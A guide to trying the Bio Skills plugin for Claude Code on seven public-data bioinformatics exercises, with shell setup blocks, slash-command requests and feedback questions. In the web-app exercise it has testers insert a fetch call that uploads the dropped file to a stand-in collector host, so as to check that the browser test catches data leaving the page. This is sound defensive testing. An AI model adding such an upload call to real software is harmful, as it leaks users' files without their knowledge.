# Try Bio Skills on a real task

These seven examples let you try Bio Skills on public data before you use it on your own work. Each takes about 45 minutes. Pick the one closest to what you normally do. If you have not used the skills at all yet, start with the 15-minute [taster](../examples/taster) first.

So far the skills have mostly been tested with an AI playing the user. Your run, with a real person answering, is the most useful feedback we can get, so please note what happens as you go (see [What to write down](#what-to-write-down)).

| # | Example | Kind of work | You will need |
| --- | --- | --- | --- |
| 1 | [Pasilla knock-down, then a figure](#1-analysis-then-figure-pasilla-knock-down) | Analysis, Figures | `uv`, `curl` |
| 2 | [Himes 2014 airway data](#2-reproduction-himes-2014-airway-data) | Reproduction | `uv`, `curl` |
| 3 | [Nextflow on SARS-CoV-2 test data](#3-pipeline-nextflow-on-the-nf-core-sarscov2-test-data) | Pipeline | `nextflow`, Docker |
| 4 | [Score a VCF against GIAB](#4-package-score-a-vcf-against-a-giab-truth-slice) | Package | `uv`, `curl` |
| 5 | [Port `samtools flagstat` to Rust](#5-rust-tool-port-samtools-flagstat) | Rust tool | `cargo`, Docker |
| 6 | [Fix a bug in a small public repo](#6-maintenance-a-real-bug-in-a-small-repo) | Maintenance | `uv`, `curl` |
| 7 | [A BED summary page that never uploads your file](#7-web-app-a-bed-interval-summary-that-never-uploads-your-file) | Web app | `node` 22+, `npm` |

All examples also need `git`. None of them needs R.

## Before you start

1. Install Bio Skills as described in the [README](../README.md#install). If you installed the plugin, every command has a prefix: type `/bio-skills:bio-scope` where this page says `/bio-scope`.
2. Work in a new scratch folder, not in a real project, and do not use data you are not allowed to share.
3. Note the time you start, and keep a tally of the questions the agent asks you.

## Set up a scratch folder

The first block of every example creates its own scratch folder (for example `$TRIAL/analysis`) and moves into it, so copy that block whole. The default location is your system's temporary folder, so nothing lands in your home folder; edit the `TRIAL=` line to use another. When you have finished and sent your notes, `rm -rf "${TMPDIR:-/tmp}/bio-skills-trial"` removes everything. Some systems clear the temporary folder on restart, so pick a permanent folder if you want to keep the results.

Each example then has two stages:

1. **In your normal terminal**, in the scratch folder: run the example's shell commands (downloads and installs). Do this before starting Claude Code.
2. **Inside Claude Code**: run `claude` in the same folder, then type the slash commands the example gives. If you later need to run a shell command yourself, open a second terminal tab in the same folder, or type it inside Claude Code with a leading `!`.

Inside Claude Code:

- For **Analysis** and **Reproduction** (examples 1 and 2), go straight to `/bio-scope`. It will offer a quick "light" path, which suits these.
- For all the others (examples 3 to 7), **run `/bio-setup` first, before `/bio-scope`.** It asks a few questions about the project (type, data policy, who reviews the science) and writes them to `.bio-skills.yaml`.
- Each example gives you a `/bio-scope` request in a grey box. Paste the whole line, command and text together, in one go. If the agent says it got no request text, paste the request again.
- If the agent offers the light path and it seems right for the task, accept it. To be asked more, type `/bio-scope thorough` instead of `/bio-scope` (full path, no question budget).
- Wherever a step below says "run" a command, you can run it yourself or ask the agent to.

## 1. Analysis then figure: pasilla knock-down

You will test whether knocking down *pasilla* changes gene expression in fly cells, then turn the main result into a figure.

```bash
TRIAL=${TMPDIR:-/tmp}/bio-skills-trial
mkdir -p "$TRIAL/analysis" && cd "$TRIAL/analysis"
git init
mkdir dl                 # downloads go here; treat them as untrusted data
printf 'dl/\n.venv/\n' > .gitignore

C=https://bioconductor.org/packages/release/data/experiment/src/contrib
V=$(curl -fsL $C/PACKAGES | awk '$0=="Package: pasilla"{f=1} f&&/^Version:/{print $2; exit}')   # current release version
cd dl
curl -fLO $C/pasilla_$V.tar.gz
tar -xzf pasilla_$V.tar.gz
cd ..
uv init --bare
uv add pydeseq2 pandas matplotlib
```

The first two lines look up the current version. The count and annotation tables are plain text in `dl/pasilla/inst/extdata/`.

Now start Claude Code (`claude`) in the same folder and type:

```text
/bio-scope Is there a difference in gene expression between the knock-down and control samples in the pasilla dataset, and make me a publication-quality figure for the main result.
```

Then follow its suggestions: `/bio-explore`, then `/bio-figure`.

## 2. Reproduction: Himes 2014 airway data

You will try to reproduce the published list of genes that respond to dexamethasone in airway smooth muscle cells, starting from processed counts.

```bash
TRIAL=${TMPDIR:-/tmp}/bio-skills-trial
mkdir -p "$TRIAL/reproduction" && cd "$TRIAL/reproduction"
git init
mkdir dl                 # downloads go here; treat them as untrusted data
printf 'dl/\n.venv/\n' > .gitignore

C=https://bioconductor.org/packages/release/data/experiment/src/contrib
V=$(curl -fsL $C/PACKAGES | awk '$0=="Package: airway"{f=1} f&&/^Version:/{print $2; exit}')   # current release version
cd dl
curl -fLO $C/airway_$V.tar.gz
tar -xzf airway_$V.tar.gz
curl -fL -o himes_table_s3.docx "https://journals.plos.org/plosone/article/file?type=supplementary&id=10.1371/journal.pone.0099625.s014"
cd ..
uv init --bare
uv add pydeseq2 pandas rdata python-docx
```

Things that may trip you up:

- The counts are stored in an R object (`.RData`). Read it with the `rdata` package; `pyreadr` cannot open this kind.
- The object has no gene names attached to its rows. Take the gene order from its own metadata, then sanity-check it with known responders: DUSP1, KLF15, FKBP5 and PER1 should all go up after dexamethasone.
- The paper's Table S3 is a Word file. Read its tables with `python-docx`.
- As in example 1, the download looks up the current Bioconductor version, because it changes with each release.

Now start Claude Code (`claude`) in the same folder and type:

```text
/bio-scope Reproduce the main differential expression result of Himes et al. 2014 (PLoS ONE, PMID 24926665, PMC4057123): the dexamethasone-responsive genes in airway smooth muscle cells, GEO GSE52778. Start from processed gene counts, not reads.
```

Then `/bio-explore`. Before running anything, it will ask you how close your numbers must be to the paper's to count as reproduced.

## 3. Pipeline: Nextflow on the nf-core sarscov2 test data

You will build a small Nextflow pipeline that aligns paired-end reads to the SARS-CoV-2 genome and counts mapped reads per sample. You need `nextflow` and Docker running.

```bash
TRIAL=${TMPDIR:-/tmp}/bio-skills-trial
mkdir -p "$TRIAL/pipeline" && cd "$TRIAL/pipeline"
git init
mkdir dl                 # downloads go here; treat them as untrusted data
printf 'dl/\n.venv/\n' > .gitignore

SHA=56591d0269db196203af3b0cb2191da22384d24a   # a fixed version of nf-core/test-datasets; do not clone the whole 35 GB repo
BASE=https://raw.githubusercontent.com/nf-core/test-datasets/$SHA/data/genomics/sarscov2
cd dl
curl -fLO $BASE/genome/genome.fasta
curl -fLO $BASE/illumina/fastq/test_1.fastq.gz
curl -fLO $BASE/illumina/fastq/test_2.fastq.gz
printf 'Source: %s\nRepository: nf-core/test-datasets, commit %s\nLicence: MIT (public test data)\n' "$BASE" "$SHA" > SOURCE.txt
cd ..
docker info > /dev/null && echo "docker ok"
nextflow -version | head -3
```

Now start Claude Code (`claude`) in the same folder and **run `/bio-setup` first, before anything else**. Do not skip it: `/bio-scope` and the later steps depend on the answers it records in `.bio-skills.yaml`. Then type:

```text
/bio-scope Build a small Nextflow pipeline that takes a sample sheet of paired-end FASTQ files, aligns them to the SARS-CoV-2 reference, and reports per-sample mapped read counts. Keep it minimal: no extra QC, trimming, variant calling or CI. The test data in dl/ is public (nf-core/test-datasets, MIT licence); its source and commit are in dl/SOURCE.txt.
```

The request points the agent at `dl/SOURCE.txt`, so it records exactly which test data you used and treats it as public. Then work through `/bio-spec`, `/bio-tickets` and `/bio-implement` (or `/bio-implement all ready` to run independent tickets in parallel).

Once the container images are downloaded, `nextflow run . -profile test,docker --outdir results_test` should finish in seconds; the first download takes longer. On an Apple silicon Mac the images run under emulation and are slower.

## 4. Package: score a VCF against a GIAB truth slice

You will build a small Python command-line tool that compares a VCF with the Genome in a Bottle (GIAB) HG002 truth set and reports precision and recall. To keep it small, you use only the first 2 Mb of chromosome 20.

```bash
TRIAL=${TMPDIR:-/tmp}/bio-skills-trial
mkdir -p "$TRIAL/package" && cd "$TRIAL/package"
git init
mkdir dl                 # downloads go here; treat them as untrusted data
printf 'dl/\n.venv/\n' > .gitignore

cd dl
B=https://ftp-trace.ncbi.nlm.nih.gov/ReferenceSamples/giab/release/AshkenazimTrio/HG002_NA24385_son/NISTv4.2.1/GRCh38
curl -fLO $B/HG002_GRCh38_1_22_v4.2.1_benchmark_noinconsistent.bed      # about 11.5 MB
cd ..
uv init --bare
uv add pysam
cd dl
uv run python - <<'EOF'
import pysam
# fetch only chr20:1-2,000,000 from the remote 156 MB VCF; pysam also downloads the .tbi index into this folder
url = "https://ftp-trace.ncbi.nlm.nih.gov/ReferenceSamples/giab/release/AshkenazimTrio/HG002_NA24385_son/NISTv4.2.1/GRCh38/HG002_GRCh38_1_22_v4.2.1_benchmark.vcf.gz"
vcf = pysam.VariantFile(url)
out = pysam.VariantFile("truth_chr20_slice.vcf", "w", header=vcf.header)
for rec in vcf.fetch("chr20", 0, 2_000_000):
    out.write(rec)
out.close()
EOF
cd ..
```

This download script has not been tested exactly as written, so it may need a fix if the remote fetch fails. Check the GIAB licence terms on their site before sharing anything you make from the data.

Now start Claude Code (`claude`) in the same folder and **run `/bio-setup` first, before anything else**. Do not skip it: `/bio-scope` and the later steps depend on the answers it records in `.bio-skills.yaml`. Then type:

```text
/bio-scope Build a small Python package with a CLI that compares a query VCF against the GIAB HG002 truth set within the confident regions and reports precision and recall for SNVs and indels. Use only the chr20 slice in dl/. Keep it minimal: no extra metrics, reports, provenance files or docs.
```

It will ask you for a query VCF to test with. Ask the agent to make one from the truth slice with a few deliberate changes, so you know exactly what precision and recall should be. Then `/bio-spec`, `/bio-tickets` and `/bio-implement` for the first ticket.

## 5. Rust tool: port `samtools flagstat`

You will rewrite `samtools flagstat` as a small Rust program that must give identical output. You need `cargo`, and Docker to run the real samtools for comparison.

```bash
TRIAL=${TMPDIR:-/tmp}/bio-skills-trial
mkdir -p "$TRIAL/rust-tool" && cd "$TRIAL/rust-tool"
git init
mkdir dl                 # downloads go here; treat them as untrusted data
printf 'dl/\n.venv/\n' > .gitignore

REF=quay.io/biocontainers/samtools:1.21--h50ea8bc_0
docker pull --platform linux/amd64 $REF
T=https://raw.githubusercontent.com/samtools/samtools/1.21/test
cd dl
curl -fLO $T/mpileup/1read.bam
curl -fLO $T/dat/test_input_1_a.bam
cd ..
docker run --rm --platform linux/amd64 -v "$PWD/dl:/data" $REF samtools flagstat /data/1read.bam
cargo --version
```

Some of samtools' own test files are broken on purpose, so stick to normal BAM files like the two above, taken from a fixed release (1.21). Note the container image name and its digest (`docker images --digests`). On an Apple silicon Mac the real samtools runs under emulation and is slow on big comparisons.

Now start Claude Code (`claude`) in the same folder and **run `/bio-setup` first, before anything else**. Do not skip it: `/bio-scope` and the later steps depend on the answers it records in `.bio-skills.yaml`. Then type:

```text
/bio-scope Port samtools flagstat to a small Rust CLI that gives identical output on well-formed BAM files. Keep it minimal: flagstat only, no other samtools commands.
```

Then `/bio-spec`, `/bio-tickets` and `/bio-implement`. For a port, the first ticket is a script that runs the real samtools and records its output, so there is something to compare against.

## 6. Maintenance: a real bug in a small repo

You will fix a real coordinate bug in [pyfaidx](https://github.com/mdshw5/pyfaidx), a small Python library for reading FASTA files, without changing anything else it does. The bug was fixed upstream in 2026; you start from the code just before that fix, so everyone gets the same bug and can check their fix against the maintainers' own test at the end.

```bash
TRIAL=${TMPDIR:-/tmp}/bio-skills-trial
mkdir -p "$TRIAL/maintenance" && cd "$TRIAL/maintenance"
git init
mkdir dl                 # downloads go here; treat them as untrusted data
printf 'dl/\n.venv/\n' > .gitignore

SHA=5071292172314b4075fb740d6af034f5843a2f69    # pyfaidx just before the fix
curl -fL https://github.com/mdshw5/pyfaidx/archive/$SHA.tar.gz | tar -xz -C dl
mv dl/pyfaidx-$SHA dl/pyfaidx
cd dl/pyfaidx
git init -q && git add -A && git -c user.name=trial -c user.email=trial@example.invalid commit -qm "pyfaidx at $SHA"   # fresh history, without the fix
uv venv && uv pip install --python .venv/bin/python -e . pytest   # into this folder's .venv, even if another is active
cd ../..
```

To get the most out of it, do not look up the upstream fix until you have finished. Work in `dl/pyfaidx` (or copy it out of `dl/` so your own git repo tracks it).

Now start Claude Code (`claude`) in the same folder and **run `/bio-setup` first, before anything else**. Do not skip it: `/bio-scope` and the later steps depend on the answers it records in `.bio-skills.yaml`. Then type:

```text
/bio-scope pyfaidx in dl/pyfaidx reports the wrong coordinates for part of a reversed sequence: `Fasta('tests/data/chr17.hg19.part.fa')['chr17'][100:110].reverse[8:2:-1]` is labelled chr17:99-112, but it is 6 bases taken from chr17:101-110, and slicing it again raises a length error. Fix it without changing any other behaviour. Keep it minimal: no restructuring or extra tests beyond the fix.
```

Then `/bio-tickets` (a small fix needs no spec, and should be one ticket) and `/bio-implement`. The ticket should first record the library's current output, then fix the bug.

When the fix is in, check the fix against the test the maintainers wrote for it (in a second terminal tab in the scratch folder, or inside Claude Code with a leading `!`):

```bash
curl -fL -o dl/upstream_test.py https://raw.githubusercontent.com/mdshw5/pyfaidx/83a1475/tests/test_reverse_sequence_coordinates.py
cp dl/upstream_test.py dl/pyfaidx/tests/ && cd dl/pyfaidx && .venv/bin/python -m pytest -q -o addopts="" tests/upstream_test.py   # addopts="" stops pyfaidx's settings adding its whole suite
```

All 48 cases should pass (40 fail before the fix). Some of pyfaidx's other tests need data that is downloaded separately, so they may fail on any copy; that is not your change.

## 7. Web app: a BED interval summary that never uploads your file

You will build a web page that summarises a BED file you drop on it, entirely in the browser: the file must never be sent anywhere. You need `node` 22 or later and `npm`. The test data is a tiny made-up BED file.

```bash
TRIAL=${TMPDIR:-/tmp}/bio-skills-trial
mkdir -p "$TRIAL/webapp" && cd "$TRIAL/webapp"
git init
mkdir dl                 # downloads go here; treat them as untrusted data
printf 'dl/\n.venv/\n' > .gitignore

node --version && npm --version
npm create vite@latest vite-starter -- --template react-ts --no-interactive   # starter skeleton; the agent will delete the demo
cp -R vite-starter/. . && rm -rf vite-starter                                 # move it into this folder
printf 'dl/\n.venv/\nnode_modules/\ndist/\ntest-results/\n' >> .gitignore      # the starter replaced .gitignore
printf '#build=toy1\nchr1\t0\t1\tfirst\t0\t+\nchr1\t100\t200\tmid\t0\t-\nchr1\t999\t1000\tlast\t0\t+\nchr2\t0\t10\tc\t0\t.\n' > dl/example.bed
npm install
npx playwright install chromium                   # about 100 MB, needs network once
```

The starter project is created in a subfolder and moved up, because `npm create vite` will not start in a folder that already has files. Now start Claude Code (`claude`) in the same folder and **run `/bio-setup` first, before anything else**, choosing project type `webapp`. Do not skip it: `/bio-scope` and the later steps depend on the answers it records in `.bio-skills.yaml`. Then type:

```text
/bio-scope Build a static, client-side web app where I drop a BED file and it shows the number of intervals, the total bases covered and the intervals drawn on a 1,000 base toy contig. The file must never leave the browser. Use dl/example.bed as the first test file; the genome build is the toy build in its first line. Keep it minimal: no extra statistics or features.
```

Then `/bio-spec`, `/bio-tickets` and `/bio-implement` for the first ticket, which should be the smallest working page: load the test file and show one number. When it is done, check it yourself (in a second terminal tab in the scratch folder, or inside Claude Code with a leading `!`):

```bash
npm ci                 # installs the exact versions recorded in package-lock.json
npm test               # unit tests (Vitest)
npm run build          # builds the site into dist/
npm run e2e            # browser test that no data leaves the page
cat .nvmrc             # the Node version the site will be built with
```

The browser test should take seconds. Now try to break it: add a line that sends data away, such as `fetch("https://collector.example.invalid/upload", ...)` in the file handler, rebuild, and run `npm run e2e` again. It should fail. If it still passes, please tell us: that is the most important thing this kind of work must catch. Do not publish the site to GitHub Pages as part of the trial.

## What to write down

As you work, note:

- Questions you were asked that you did not need to answer, or that were asked twice.
- Each time you had to correct the agent, and what you said. This is the most useful thing you can send us.
- Anything the skills made you do that you would normally skip, and anything you would normally do that they never mentioned.
- Whether the agent ever copied sample IDs, records or anything sensitive-looking into its output.

## When you finish

Answer these in a few lines each:

1. Which example, and did you take the light path?
2. How long it took, and how long you think it would have taken you without the skills.
3. How many questions you answered.
4. Did it catch anything you might have missed (a bug, a confounder, a coordinate or genome-build mistake)?
5. What felt like unnecessary overhead?
6. Would you use it again for this kind of task? Why or why not?

Send your answers to the maintainer, along with the scoping note, lab log or decision records the run produced if you are happy to share them.
